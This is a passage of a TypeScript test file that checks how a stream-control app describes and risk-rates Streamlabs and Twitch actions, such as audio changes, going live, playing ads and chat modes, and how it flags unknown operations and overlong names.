  it('discloses every Streamlabs action in plain words, with names clipped', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'streamlabs_studio_mode' },
      { type: 'streamlabs_transition' },
      { type: 'multi_action', actions: [{ type: 'streamlabs_source_visibility', scene: 'Live', source: 'Face cam', op: 'hide' }, { type: 'streamlabs_audio', source: 'Mic', op: { adjust: -5 } }] },
      { type: 'streamlabs_audio', source: 'Mic', op: { set: 40 } },
      { type: 'streamlabs_audio', source: 'Mic', op: { mute: 'toggle' } },
      { type: 'streamlabs_scene', scene: 'Live' },
    ));
    expect(capabilities.streamlabs).toEqual([
      'Streamlabs studio mode: toggle', 'Streamlabs studio transition', 'Streamlabs source “Face cam” in scene “Live”: hide',
      'Streamlabs audio source “Mic”: change the level by -5%', 'Streamlabs audio source “Mic”: set the level to 40%',
      'Streamlabs audio source “Mic”: toggle mute', 'Streamlabs scene “Live”',
    ]);
    expect(capabilities.counts.streamlabs_audio).toBe(3);
    // Scenes, studio mode, items and audio are local effects: normal, like their OBS counterparts (the multi-action above raises it).
    expect(profileCapabilities(flat({ type: 'streamlabs_studio_mode' }, { type: 'streamlabs_scene', scene: 'Live' },
      { type: 'streamlabs_source_visibility', scene: 'Live', source: 'Cam', op: 'toggle' }, { type: 'streamlabs_audio', source: 'Mic', op: { set: 0 } })).risk).toBe('normal');
    expect(capabilities.obsOutputs).toEqual([]);
    expect(capabilityLines(capabilities).find(line => line.startsWith('Controls Streamlabs Desktop'))).toContain('(when Streamlabs is turned on in Settings): Streamlabs studio mode: toggle; ');
    expect(stepLabel({ type: 'streamlabs_audio', source: 'Mic', op: { mute: 'unmute' } })).toBe('Streamlabs audio source “Mic”: unmute');
    expect(capabilityLines(profileCapabilities(flat({ type: 'toggle_mute' }))).some(text => text.includes('Streamlabs'))).toBe(false);
  });

  it('rates going live, recording and loading another scene collection as elevated', () => {
    for (const action of [{ type: 'streamlabs_stream', confirm: 'press_twice' }, { type: 'streamlabs_record' }, { type: 'streamlabs_scene', scene: 'Live', collection: 'Podcast' }] as Action[]) {
      expect(profileCapabilities(flat(action)).risk, JSON.stringify(action)).toBe('elevated');
    }
    expect(profileCapabilities(flat({ type: 'streamlabs_scene', scene: 'Live', collection: 'Podcast' })).streamlabs)
      .toEqual(['Streamlabs scene “Live” in scene collection “Podcast” (loaded first when not active)']);
    expect(profileCapabilities(flat({ type: 'streamlabs_stream', confirm: 'press_twice' })).streamlabs).toEqual(['Streamlabs stream: toggle (press twice)']);
  });

  it('flags unknown ops and very long names', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'streamlabs_audio', source: 'Mic', op: { set: 40, adjust: 5 } } as unknown as Action,
      { type: 'streamlabs_source_visibility', scene: 'Live', source: 'Cam', op: 'on' } as unknown as Action,
      { type: 'streamlabs_scene', scene: 'x'.repeat(5000) },
    ));
    expect(capabilities.streamlabs[0]).toContain('(unrecognised)');
    expect(capabilities.streamlabs[1]).toBe('Streamlabs source “Cam” in scene “Live”: on (unrecognised)');
    expect(capabilities.riskReasons).toContain(tooLongReason);
  });
});

describe('twitch capabilities', () => {
  it('discloses every Twitch action in plain words, with text clipped, and names the Twitch hosts', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'twitch_chat_message', message: 'hello chat' },
      { type: 'twitch_clear_chat' },
      { type: 'twitch_slow_mode', op: 'on', duration_seconds: 30 },
      { type: 'twitch_followers_mode', op: 'toggle', duration_minutes: 60 },
      { type: 'multi_action', actions: [{ type: 'twitch_play_ad', length_seconds: 60 }, { type: 'twitch_set_stream_info', title: 'Late night', category: 'Just Chatting' }] },
      { type: 'twitch_create_stream_marker', description: 'boss fight' },
      { type: 'twitch_create_clip' },
      { type: 'twitch_open_last_clip' },
      { type: 'twitch_emote_mode', op: 'off' },
      { type: 'twitch_subscriber_mode', op: 'toggle' },
      { type: 'twitch_shield_mode', op: 'on' },
    ));
    expect(capabilities.twitch).toEqual([
      'Twitch chat message “hello chat” on your own channel',
      'Twitch clear chat: delete every chat message on your own channel',
      'Twitch slow mode: on (30 s between messages)',
      'Twitch followers-only chat: toggle (minimum follow 60 min)',
      'Twitch play a 60-second commercial on your channel (it must be live)',
      'Twitch set the stream title to “Late night” and the category to “Just Chatting” (resolved by name at run time) on your channel',
      'Twitch create a stream marker “boss fight” on your channel (it must be live)',
      'Twitch create a clip of your channel (it must be live)',
      'Twitch open the last created clip of this run in the browser',
      'Twitch emote-only chat: off',
      'Twitch subscriber-only chat: toggle',
      'Twitch shield mode: on',
    ]);
    // Playing an ad and setting the stream info are audience-facing: elevated, like going live on OBS.
    expect(capabilities.risk).toBe('elevated');
    const line = capabilityLines(capabilities).find(text => text.startsWith('Sends requests to Twitch over the internet'));
    expect(line).toContain('(api.twitch.tv and id.twitch.tv)');
    expect(line).toContain('Twitch chat message “hello chat” on your own channel');
    // Chat modes and shield mode alone stay normal.
    expect(profileCapabilities(flat({ type: 'twitch_emote_mode', op: 'toggle' }, { type: 'twitch_shield_mode', op: 'on' })).risk).toBe('normal');
    expect(stepLabel({ type: 'twitch_play_ad', length_seconds: 30 })).toBe('Twitch play a 30-second commercial on your channel (it must be live)');
    expect(capabilityLines(profileCapabilities(flat({ type: 'toggle_mute' }))).some(text => text.includes('Twitch'))).toBe(false);
  });

  it('flags unknown ops, bad durations and very long text', () => {
    const capabilities = profileCapabilities(flat(
      { type: 'twitch_shield_mode', op: 'flip' } as unknown as Action,
      { type: 'twitch_play_ad', length_seconds: 45 },
      { type: 'twitch_chat_message', message: 'x'.repeat(5000) },
    ));
    expect(capabilities.twitch[0]).toContain('(unrecognised)');
    expect(capabilities.twitch[1]).toContain('(unrecognised)');
    expect(capabilities.riskReasons).toContain(tooLongReason);
  });
});
